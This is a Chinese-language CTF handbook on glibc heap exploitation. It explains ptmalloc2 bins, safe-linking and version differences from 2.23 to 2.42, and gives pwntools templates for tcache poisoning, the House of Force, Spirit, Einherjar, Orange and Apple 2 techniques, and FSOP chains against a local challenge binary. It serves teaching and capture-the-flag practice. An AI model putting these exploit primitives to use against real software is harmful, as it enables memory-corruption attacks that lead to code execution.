---
title: CTF Pwn - glibc 堆利用与 House 系列技术手册
categories:
  - pwn
topics:
  - ptmalloc2
  - tcache
  - unsorted bin
  - small bin
  - large bin
  - safe-linking
  - house of force
  - house of spirit
  - house of einherjar
  - house of orange
  - house of apple 2
  - FSOP
signals:
  - malloc/free 菜单题
  - 堆溢出与 off-by-null
  - UAF 与 double free
  - tcache poisoning
  - 只能泄露 heap 地址
  - libc 版本不确定
load_when: 题目出现 malloc/free/edit/show 菜单、堆溢出或 UAF 时，用来判断 glibc 版本并选择 tcache、unsorted bin、largebin attack 或 FSOP 路线。
---

# CTF Pwn - glibc 堆利用与 House 系列技术手册

> **适用版本**: glibc 2.23 – 2.42（Ubuntu 16.04 / 18.04 / 20.04 / 22.04 / 24.04 自带版本均已覆盖）
> **最后更新**: 2026-11-28
> **覆盖**: ptmalloc2 结构与 bin 行为、UAF / double free / off-by-one / overlap、House of Force / Spirit / Einherjar / Orange / Apple 2、FSOP、safe-linking、2.27 → 2.42 版本差异与版本探测
> **参考**: how2heap、glibc MallocInternals、sourceware libc-announce、ctf-wiki

---

## Table of Contents

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
  - [Step 1 版本确认与保护检查](#step-1-版本确认与保护检查)
- [常见变体与绕过](#常见变体与绕过)
  - [House of Apple 2 与 FSOP 链](#house-of-apple-2-与-fsop-链)
- [工具与脚本模板](#工具与脚本模板)
  - [tcache poisoning 模板](#tcache-poisoning-模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

---

堆题的胜负手不在"会不会背 House"，而在两分钟内判断出**手上到底是哪一个原语、目标 glibc 是什么版本**。同一个 UAF，在 2.27 上是三次 malloc 就能写 `__free_hook`，在 2.35 上要先泄露 heap 解 safe-linking，再面对已经消失的 hooks。

## 识别与 Triage

五分钟内要做完的事：

1. `checksec` 拿保护，重点看 `Full RELRO`（决定能不能打 GOT）与 `PIE`（决定堆地址是否依赖泄露）。
2. 判断是否附带 `libc.so.6` / `ld-*.so`；没有就按 2.27 / 2.31 / 2.35 三档先写"版本无关"的部分（泄露 + 原语），最后再补偏移。
3. 反编译出菜单的四个边界：`size` 上限、`index` 范围、是否允许重复 `free`、`free` 后指针是否置空。
4. 记录每次申请**实际可控字节数**：`malloc(n)` 的可用空间通常是 `align16(n + 8) - 8`，比 `n` 多出的那 8 字节经常是 off-by-null 的入口。
5. 找泄露源：`show` 能否读已释放 chunk（unsorted bin 的 `fd` 是 libc 地址）、tcache 的 `fd` 是堆地址。

| 观察到的情况 | 优先路线 |
| --- | --- |
| 有 add/edit/show/free 四件套，编辑无长度校验 | tcache poisoning → 任意写，最稳 |
| 只能 add/delete，没有 edit，但有溢出 | House of Orange 泄露 + FSOP / House of Apple 2 |
| `free` 不置空，`show` 还在 | UAF 泄露 + 污染 `fd`，2.32 后先解 safe-linking |
| 溢出恰好 1 字节且为 `\x00` | off-by-null → 伪造 `prev_size` → House of Einherjar 造 overlap |
| 申请 size 不受限且能写 top chunk | House of Force（2.29 之前）/ 直接改 top 走 sysmalloc |
| 能泄露 libc 且有两次 largebin 机会 | largebin attack → `_IO_list_all` → FSOP |
| 只有一次写、地址已知 | `__free_hook`（≤2.33）或 `exit_funcs` / `_IO_2_1_stdout_` |

一个常被忽略的 triage 信号：程序是否 `setvbuf(stdout, 0, 2, 0)`。没有的话，利用成功前必须 `fflush` 或依赖 `exit` 的 flush 行为，否则远程收不到输出。

## 核心知识点

### ptmalloc2 内存布局与 chunk 结构

ptmalloc2 是 Wolfram Gloger 在 dlmalloc 基础上加多线程支持的分支，glibc 的 `malloc` 实现就是它。每个线程绑定一个 `arena`，主线程用 `main_arena`，其余通过 `mmap` 申请 `HEAP_MAX_SIZE` 大小的堆段。

```c
struct malloc_chunk {
  INTERNAL_SIZE_T mchunk_prev_size;  /* 前一个 chunk 空闲时才有效，否则被借用为数据 */
  INTERNAL_SIZE_T mchunk_size;       /* 本 chunk 总大小 | 低 3 位标志 */
  struct malloc_chunk *fd;           /* 空闲链表前驱，仅空闲块有效 */
  struct malloc_chunk *bk;           /* 空闲链表后继 */
  struct malloc_chunk *fd_nextsize;  /* 仅 largebin 空闲块有效 */
  struct malloc_chunk *bk_nextsize;
};
```

| 字段/常量 | 值 | 说明 |
| --- | --- | --- |
| `PREV_INUSE` | `0x1` | 前一块正在使用，`prev_size` 可被前一块占用 |
| `IS_MMAPPED` | `0x2` | 该块由 `mmap` 直接分配 |
| `NON_MAIN_ARENA` | `0x4` | 属于线程 arena |
| `SIZE_SZ` | 8（x86-64）/ 4（x86） | 指针宽度 |
| `MINSIZE` | `0x20` | 最小 chunk（含 header） |
| 默认 `mmap` 阈值 | `0x20000`（128 KiB） | 超过则走 `mmap`，`mp_.mmap_threshold` 会动态上调 |

`malloc(n)` 的真实 chunk 大小由 `request2size` 决定：`align16(n + 8)`，下限 `0x20`。因此 `malloc(0x18)` 得到 `0x20` 的 chunk，用户可用 `0x18` 字节；`malloc(0x68)` 得到 `0x70`，可用 `0x68`。`malloc_usable_size()` 返回的就是这个可用值，它比 `chunk_size - 8` 相等。

### bin 的分类与行为

| bin 类型 | 大小范围（x86-64） | 链表形态 | 关键行为 |
| --- | --- | --- | --- |
| tcache | `0x20` – `0x410`，64 个 bin | 单向，`next` + `key` | 2.26 引入；优先于一切 bin，LIFO |
| fastbin | `≤ 0x80`（`global_max_fast`） | 单向，仅 `fd` | 不合并，`free` 时不改 `PREV_INUSE` |
| unsorted bin | 其余所有非 fastbin 块 | 双向循环 | `free` 的入口；`malloc` 时在此扫描分流 |
| smallbin | `0x20` – `0x3f0` | 双向循环 | 精确匹配，FIFO |
| largebin | `≥ 0x400` | 双向 + `fd_nextsize` 大小链 | 按大小排序，可拆分 remainder |

`free` 的走向：先试 tcache（`tc_idx < mp_.tcache_bins`，count 未满则直接入链），满则看是否 fastbin，再否则进入 unsorted bin 并尝试与前后块合并。`malloc` 的走向：tcache → fastbin → smallbin → 大循环处理 unsorted bin → 在 largebin 中 best fit 拆分 → top chunk。

unsorted bin 的取出逻辑是从 `bk` 端取（即最后插入的块先被检查），取出后：大小正好匹配则直接返回，否则归入 smallbin 或 largebin。**当 bin 中只有一块时，它的 `fd` 与 `bk` 都指向 `main_arena + 0x60` 附近**，这个指针就是最常用的 libc 泄露来源。

### tcache 与 safe-linking

`tcache_perthread_struct` 本身就是堆上的第一个 chunk（`0x290` 大小）：先是 64 个 `uint16_t counts`，再是 64 个指针 `entries`。所以溢出 `tcache_perthread_struct` 可以直接伪造整条链，比污染单个 chunk 更暴力。

```c
typedef struct tcache_entry {
  struct tcache_entry *next;  /* 位于 chunk 用户区起始处 */
  struct tcache_entry *key;   /* 2.29 起用于 double free 检测 */
} tcache_entry;
```

2.29 起 `free` 会检查 `e->key == tcache`，命中则遍历该 bin 找同指针，报 `free(): double free detected in tcache 2`。绕过方式只有三种：改掉 `key` 字段、让同一地址在不同 bin 中出现、或者干脆走 fastbin/unsorted 路线。

safe-linking 从 2.32 开始作用于 tcache 的 `next`、fastbin 的 `fd`、largebin 的 `fd_nextsize`：

```c
#define PROTECT_PTR(pos, ptr) ((__typeof (ptr)) ((((size_t) pos) >> 12) ^ ((size_t) ptr)))
#define REVEAL_PTR(ptr)  PROTECT_PTR (&ptr, ptr)
```

`pos` 是**存放该指针的地址**，不是 chunk 地址。对 tcache 而言，`pos = chunk + 0x10`，于是：

```python
# 已知存储值 enc，求真实 next / 或已知 next 求要写入的 enc
next_ptr = enc ^ ((chunk_addr + 0x10) >> 12)
enc      = next_ptr ^ ((chunk_addr + 0x10) >> 12)
# 当 next 为 NULL 时，enc 就是 (chunk+0x10) >> 12，可直接泄露堆地址
heap_leak = enc << 12
```

这条"泄露低 12 位为 0 的堆地址"的性质，让 2.32+ 的堆题即使没有 `show` 也能靠 tcache 里残留的加密 `fd` 反推 heap 基址——前提是能读到那 8 字节。

### 关键漏洞原语

| 原语 | 触发条件 | 直接后果 |
| --- | --- | --- |
| UAF | `free` 后不置空且仍可 edit/show | 读 `fd` 泄露；改 `fd` 做 tcache poisoning |
| double free | 连续两次 `free` 同一块 | tcache dup / fastbin dup，制造重叠申请 |
| off-by-null | 写入长度多 1 字节且为 `\x00` | 清掉下一块的 `PREV_INUSE`，触发后向合并 |
| off-by-one（非零） | 改到下一块 `size` 最低字节 | 扩大 chunk，直接 overlap |
| heap overflow | 编辑长度大于申请长度 | 覆盖相邻块 header 或相邻块数据 |
| unlink | 伪造 `fd`/`bk` 且通过双向链表校验 | 任意地址写一个指针（2.32 后需过 `chunksize` 校验） |
| fastbin dup | 构造 `fastbin->fd` 指向目标 | 申请到任意地址（需伪造合法 size 字段） |

unlink 的校验条件是 `FD->bk == P && BK->fd == P`。2.32 之后 `unlink_chunk` 还会先比较 `chunksize(P) != prev_size(next_chunk(P))`，所以伪造块必须自带一个"看起来合理"的 `prev_size`。标准解法是让 `fd`/`bk` 指向自己附近的受控位置，使两个反向指针恰好指回 `P`。

### glibc 2.27 到 2.42 的关键差异

| 版本 | 变化 | 对利用的影响 |
| --- | --- | --- |
| 2.26 | 引入 tcache | 小块的 `free` 不再进 fastbin，双 free 门槛骤降 |
| 2.27 | tcache 暂无 `key` 校验（Ubuntu 18.04） | `tcache dup` 直接可用，`__free_hook` 是首选目标 |
| 2.29 | tcache 加 `key`；unsorted bin 取出时校验 `bck->fd`；top size 校验 | unsorted bin attack 失效，House of Force 基本报废 |
| 2.31 | 大量 `malloc_printerr` 前的边界检查 | 伪造 size 必须过 `system_mem`、对齐、`next size` 检查 |
| 2.32 | safe-linking 全面落地 | 堆指针必须加密写入，需要 heap 泄露 |
| 2.34 | 移除 `__malloc_hook` / `__free_hook` | 控制流劫持转向 FSOP、`exit_funcs`、`_IO_2_1_stdout_` |
| 2.35 | Ubuntu 22.04 常见版本 | `_IO_wfile_jumps` + House of Apple 2 稳定可用 |
| 2.38 – 2.40 | 继续加固 IO 与 unlink 路径 | 老 payload 常报 `malloc(): corrupted top size` 或 vtable 错误 |
| 2.41 | `dlopen` 不再把栈改成可执行 | `__libc_dlopen_mode` 类老套路失效 |
| 2.42 | tcache 支持大块：`glibc.malloc.tcache_max` 最大 `4194304`，64 个小 bin + 12 个大 bin，每 bin 默认 7 个；新增 `glibc.rtld.execstack` 兼容开关 | 更大范围的 chunk 会滞留在 tcache，泄露与重叠时机改变 |

2.42 起 `GLIBC_TUNABLES=glibc.malloc.tcache_max=65536` 会让 `0x410` 以上的块也进 tcache：原本靠 unsorted bin 泄露 libc 的题，变成 tcache 里只剩加密堆指针，整条链都要重算。

## 攻击链与解题流程

### Step 1 版本确认与保护检查

```bash
checksec --file=./chall
./libc.so.6                       # 直接执行会打印 "GNU C Library (Ubuntu GLIBC 2.35-...) stable release version 2.35."
strings -a libc.so.6 | grep -m1 'GNU C Library'
readelf -sW libc.so.6 | awk '/GLIBC_2\.(3[0-9]|4[0-9])/{print $8}' | sort -u | tail
```

`readelf` 那条能看出 libc 导出的最高符号版本，例如出现 `GLIBC_2.38` 就说明至少是 2.38。没有 libc 文件时，用泄露的函数地址去 libc-database / libc.rip 反查。

### Step 2 建立原语地图

先在本地把每个操作的边界写成表格，再用 gdb 打印真实 chunk 地址，确认"申请 size → chunk size → 用户区偏移"三者对得上。

```python
from pwn import *

context(log_level='debug', arch='amd64', os='linux')

def start():
    return process('./chall') if not args.REMOTE else remote('127.0.0.1', 9999)

p = start()

def add(idx, size, data=b'A'):
    p.sendlineafter(b'> ', b'1')
    p.sendlineafter(b'index: ', str(idx).encode())
    p.sendlineafter(b'size: ', str(size).encode())
    p.sendafter(b'data: ', data)

def free(idx):
    p.sendlineafter(b'> ', b'2')
    p.sendlineafter(b'index: ', str(idx).encode())

def show(idx):
    p.sendlineafter(b'> ', b'3')
    p.sendlineafter(b'index: ', str(idx).encode())
    return p.recvline().strip()

def edit(idx, data):
    p.sendlineafter(b'> ', b'4')
    p.sendlineafter(b'index: ', str(idx).encode())
    p.sendafter(b'data: ', data)
```

对应的 gdb 观察：

```text
pwndbg> heap
pwndbg> bins
pwndbg> vis_heap_chunks
pwndbg> p main_arena.top
pwndbg> p &main_arena
pwndbg> x/4gx 0x555555559000
```

### Step 3 泄露 heap 与 libc

heap 泄露来自 tcache 里最后一个块的 `fd`（2.32 之前是 `0`，之后是 `(pos>>12)` 的加密值）或 unsorted bin 的 `bk`。libc 泄露走 unsorted bin：申请两个超过 tcache 范围的块（如 `0x500`），`free` 一个，其 `fd`/`bk` 即为 `main_arena + 0x60` 附近。

```python
add(0, 0x500)
add(1, 0x20, b'/bin/sh\x00')
free(0)                      # 0x510 > tcache 上限，进 unsorted bin
leak = u64(show(0).ljust(8, b'\x00'))
libc_base = leak - libc.sym['main_arena'] - 0x60
```

`main_arena` 与 `__malloc_hook` 的差值随版本变化，2.27 与 2.35 不同；先 `libc.sym['main_arena']` 读取，别手写 `0x3ebc40` 这类硬编码。

### Step 4 任意写与 chunk 重叠

拿到 heap 地址后，tcache poisoning 是最短路径：

```python
free(1); free(2)                                  # 链：2 -> 1
pos = chunk2 + 0x10                               # 2 号块 fd 字段所在地址
edit(2, p64(target ^ (pos >> 12)))                # safe-linking 编码
add(3, 0x20)                                      # 取回 2
add(4, 0x20)                                      # 返回 target，此后 edit(4) 即任意写
```

若目标区域前 16 字节不可写（如 `__free_hook` 已被移除、`_IO_list_all` 附近有不可写页），改申请 `target - 0x10`，把 header 写坏也无所谓，只要后续不用 free。

### Step 5 劫持控制流

按版本分档：

| 版本 | 目标 | 备注 |
| --- | --- | --- |
| ≤ 2.33 | `__free_hook = system` | 再 `free("/bin/sh")` 即可 |
| 2.34 – 2.35 | `_IO_list_all` → 伪 `_IO_FILE`（FSOP） | 需同时伪造 `_wide_data` 与 vtable |
| 2.35+ 备选 | `__exit_funcs` 的 `flavor == ef_free` 项 | 指针经 `PTR_MANGLE`（`rol(ptr ^ guard, 17)`）加密 |
| 通用备选 | 栈上返回地址 + one_gadget | 需要栈地址泄露，堆题里较难 |

### Step 6 本地复现与远程对齐

本地 `libc` 与远程不一致是最常见的"本地通、远程崩"，对齐手段：

```bash
patchelf --set-interpreter ./ld-2.35.so --set-rpath . ./chall
LD_PRELOAD=./libc.so.6 ./chall        # 或 patchelf --replace-needed libc.so.6 ./libc.so.6
```

再核对三件事：`main_arena` 偏移、`system` 偏移、`_IO_wfile_jumps` 偏移。三者任一不符，远程必然在最后一步崩。

## 常见变体与绕过

### House of Force

适用：能溢出覆盖 top chunk 的 `size`，且目标 glibc ≤ 2.28。核心是把 top 的 size 改成 `-1`（`0xffffffffffffffff`），让 `chunksize()` 变成极大值，之后任意大的申请都会从 top 切分。

```python
# top_chunk 为 top 的 chunk 头地址（chunk 指针，不是 user 指针）
edit(0, b'A' * 0x18 + p64(0xffffffffffffffff))
evil_size = target - 0x10 - top_chunk      # 使 chunk2mem(新 top) == target
add(1, evil_size & 0xffffffff)             # 参数是 size_t，负值同样可行
add(2, 0x20)                               # 返回 target
```

坑：2.29 起 `_int_malloc` 有 `size > av->system_mem` 校验，直接报 `malloc(): corrupted top size`；`evil_size` 必须 16 字节对齐且为正；目标地址必须高于当前 top。

### House of Spirit

适用：能把伪造 chunk 的地址交给 `free()`（例如栈上数组、全局缓冲区），随后再 `malloc` 回来获得一块"位于栈上"的 chunk 用于覆盖返回地址。

```c
// 在栈上伪造：prev_size 随意，size 需对齐且落在 tcache/fastbin 范围内
uint64_t fake[4] = {0, 0x41, 0, 0};
free(&fake[2]);          // 要求 &fake[2] 处 size == 0x41
```

坑：`free` 会检查 `size` 的对齐与范围，还会看下一块的 `size` 是否"离谱"（`free(): invalid next size`），所以伪块后面要再垫一个合法 size；2.29+ 走 tcache 时还会写 `key`，那块内存必须可写。

### House of Einherjar

适用：off-by-null 清掉下一块的 `PREV_INUSE`，配合可控的 `prev_size` 让 `free` 触发后向合并，把 top 或某个块"拉"到前面，形成大块重叠。

三步：

1. 在可控区域内伪造一个 chunk `P`，让 `P` 的 `fd`/`bk` 满足 `FD->bk == P && BK->fd == P`（自指布局：`fd = &P - 0x18`，`bk = &P - 0x10` 之类，按实际偏移调整）。
2. 溢出 1 字节 `\x00` 到下一块 `size` 的最低字节，清掉 `PREV_INUSE`。
3. 写入 `prev_size = 当前块地址 - P地址`，`free` 当前块，触发 `unlink` 与合并。

坑：2.32 之后 `unlink_chunk` 先比 `chunksize(P) == prev_size(next_chunk(P))`，`prev_size` 必须与伪造块的真实 size 一致；合并后的块要能覆盖到目标（通常是另一个 chunk 的 header 或 `tcache_perthread_struct`）。

### House of Orange 与无 free 泄露

适用：没有 `free` 功能，但有堆溢出，需要先拿到 libc。核心是让 top chunk 变小，迫使下一次 `malloc` 走 `sysmalloc`，旧 top 被释放进 unsorted bin。

```python
edit(0, b'A' * 0x18 + p64(0xc01))   # 把 top size 改小
add(1, 0x1000)                      # 请求大于 top → sysmalloc → 旧 top 入 unsorted
leak = u64(show(0).ljust(8, b'\x00'))
libc_base = leak - libc.sym['main_arena'] - 0x60
```

原始版本后半段用 unsorted bin attack 覆盖 `_IO_list_all`，但 2.29 起被 `bck->fd != victim` 校验拦死；现代做法只保留"泄露"一步，劫持换成 largebin attack + FSOP。

### House of Apple 2 与 FSOP 链

调用链（源码版本以 2.35 为例）：

```text
exit → __run_exit_handlers → _IO_cleanup → _IO_flush_all_lockp
     → _IO_wfile_overflow → _IO_wdoallocbuf
     → *(fp->_wide_data->_wide_vtable + 0x68)(fp)
```

因此只需让 `_IO_list_all` 指向一块可控内存，并在其中伪造 `_IO_FILE`、`_wide_data`、`_wide_vtable` 三层结构。关键偏移：

| 偏移 | 内容 | 值 |
| --- | --- | --- |
| `fp + 0xa0` | `_wide_data` | 指向可控堆块 1 |
| `fp + 0xd8` | `vtable` | 必须是 libc 内的 `_IO_wfile_jumps` |
| `wide + 0x18` | `_wide_data->_IO_write_base` | 0（让 `_IO_wfile_overflow` 进入分配分支） |
| `wide + 0x30` | `_IO_buf_base` | 0 |
| `wide + 0xe0` | `_wide_vtable` | 指向可控堆块 2 |
| `wide2 + 0x68` | `__doallocate` 槽位 | 目标函数（如 `system`） |

flags 必须同时满足：不等于 `_IO_NO_WRITES (0x8)`、`_IO_CURRENTLY_PUTTING (0x800)`、`_IO_UNBUFFERED (0x2)`；`_flags` 常取 `0` 或 `0x8000` 这类干净值。vtable 必须落在 `__start___libc_IO_vtables` 与 `__stop___libc_IO_vtables` 之间，否则 `_IO_vtable_check` 会打印 `Fatal error: glibc detected an invalid stdio handle` 并退出。

把 `_IO_list_all` 改成堆地址需要一个"写堆指针到任意地址"的原语，largebin attack 正好提供：它写出去的值是新插入块自身的地址。

```python
# 步骤骨架：两个 largebin chunk A/B，改 A 的 bk_nextsize 指向 _IO_list_all - 0x20
# 再 free 一个比 A 小的 largebin 块 B，触发插入时的指针回写
edit(a_idx, p64(0) + p64(io_list_all - 0x20))
free(b_idx)          # 触发 largebin 排序，把 B 的地址写到 _IO_list_all
```

各版本 largebin 分支校验不同，务必用 `pwndbg> bins` 断点确认写入真的发生。

### 2.32 之后的 safe-linking 对策

| 场景 | 对策 |
| --- | --- |
| 有 `show` 且能读 freed chunk | 读加密 `fd`，`enc << 12` 直接得 heap 页地址 |
| 无 `show` 但有溢出 | 溢出 `tcache_perthread_struct` 的 `entries`，一次控制整条链 |
| 只能写一次 | 用 `%hn` 式局部覆写，只改堆指针低 2 字节，避开加密 |
| 目标是 libc 而非 heap | 攻击目标本身不需要 safe-linking，例如 `_IO_list_all` |

还有一种绕法：只覆写堆指针低 12 位，让目标留在同一区域，避开整条 safe-linking 计算。

## 工具与脚本模板

### pwndbg 命令速查

| 命令 | 作用 |
| --- | --- |
| `heap` | 列出所有堆块与大小 |
| `bins` | 打印 tcache / fastbin / unsorted / small / large 全链表 |
| `vis_heap_chunks` | 以 chunk 为单位可视化堆 |
| `tcachebins` | 只看 tcache，标出 count 与链 |
| `p main_arena` | 查看 arena 的 top、bins、system_mem |
| `p &__free_hook` | 确认符号是否存在（2.34+ 会报 no symbol） |
| `x/8gx $heap_base+0x10` | 直接看 `tcache_perthread_struct` 的 counts |

### tcache poisoning 模板

```python
from pwn import *

context(arch='amd64', os='linux', log_level='info')
libc = ELF('./libc.so.6', checksec=False)
elf = ELF('./chall', checksec=False)

def poison(p, chunk_addr, target, idx_free, idx_alloc):
    """chunk_addr: 被污染块的 chunk 头地址; target: 想申请到的地址"""
    pos = chunk_addr + 0x10                 # fd 字段位置
    enc = target ^ (pos >> 12)              # safe-linking 编码
    edit(idx_free, p64(enc))
    add(idx_alloc, 0x20)
    add(idx_alloc + 1, 0x20)                # 返回 target
    return target
```

## 易错点与验证

| 现象 | 原因 | 处理 |
| --- | --- | --- |
| `free(): invalid pointer` | `free` 的不是 `malloc` 返回的指针，或伪块未对齐 | 检查伪块地址是否 16 字节对齐、`size` 是否合法 |
| `free(): double free detected in tcache 2` | 2.29+ 的 `key` 校验 | 先 edit 覆盖 `key` 字段，或改走 fastbin |
| `malloc(): corrupted top size` | 2.29+ 的 top size 校验 | House of Force 不可用，改 overlap 或 largebin |
| `malloc(): unsorted double linked list corrupted` | unsorted bin 的 `bk->fd` 被改坏 | 确认写入位置没踩到 `fd`/`bk`，或先修复链表 |
| 远程无回显 / 卡住 | `stdout` 未 flush，或 `exit` 未触发 | 加 `fflush`，或让程序正常 `return` |
| 本地成功远程失败 | libc 不一致 | `patchelf` 对齐 ld 与 libc，核对三个偏移 |
| `_IO_vtable_check` 报错 | vtable 不在合法区间 | 用 `_IO_wfile_jumps`，别指向堆 |
| `realloc(): invalid next size` | 溢出踩坏相邻块 size | 缩短写入，或先修 size |

验证顺序：先 `heap` 看块大小是否符合预期 → `bins` 看链表方向与 count → 断点下在 `free`/`malloc` 返回处确认地址 → 最后用 `%p` 或 `show` 比对泄露值。

## 进阶方向

- 与栈题结合：堆上拿到的任意写可以打到栈上返回地址，参考 [knowledge/pwn-stack-rop.md](pwn-stack-rop.md)。
- 与沙箱结合：堆题拿到 ROP 后还要写 ORW shellcode，参考 [knowledge/pwn-shellcode-seccomp.md](pwn-shellcode-seccomp.md)。
- 非 x86 的堆：AArch64 上 safe-linking 与 `main_arena` 偏移全部不同，参考 [knowledge/pwn-arch-platform.md](pwn-arch-platform.md)。
- 内核方向：`msg_msg`、`pipe_buffer` 与用户态堆共享"重叠即任意写"的思路，参考 [knowledge/kernel-pwn.md](kernel-pwn.md)。
- 版本考古：how2heap 按版本分目录，2.27 / 2.31 / 2.35 / 2.39 各跑一遍比读十篇博客有效。

## 参考来源

- [how2heap（各版本堆利用示例集）](https://github.com/shellphish/how2heap) — 访问于 2026-11-28
- [glibc MallocInternals](https://sourceware.org/glibc/wiki/MallocInternals) — 访问于 2026-11-28
- [glibc 2.42 发布公告](https://sourceware.org/pipermail/libc-announce/2025/000048.html) — 访问于 2026-11-28
- [glibc 2.42 large tcache allocations](https://jamesainslie.dev/blog/glibc-242-large-tcache-allocations) — 访问于 2026-11-28
- [how2heap 版本兼容矩阵](https://deepwiki.com/shellphish/how2heap/9-version-compatibility) — 访问于 2026-11-28
- [ctf-wiki 堆概述](https://ctf-wiki.org/pwn/linux/user-mode/heap/ptmalloc2/heap-overview/) — 访问于 2026-11-28
- [ctf-wiki tcache 实现](https://ctf-wiki.org/pwn/linux/user-mode/heap/ptmalloc2/implementation/tcache/) — 访问于 2026-11-28
- [House of Apple 2 分析](https://www.cnblogs.com/mazhatter/p/18475605) — 访问于 2026-11-28
- [Safe-Linking: Eliminating a 20 Year-Old malloc Exploit Primitive](https://research.checkpoint.com/2020/safe-linking-eliminating-a-20-year-old-malloc-exploit-primitive/) — 访问于 2026-11-28
- [pwndbg](https://github.com/pwndbg/pwndbg) — 访问于 2026-11-28
- [glibc 源码镜像（含 malloc.c）](https://github.com/bminor/glibc) — 访问于 2026-11-28
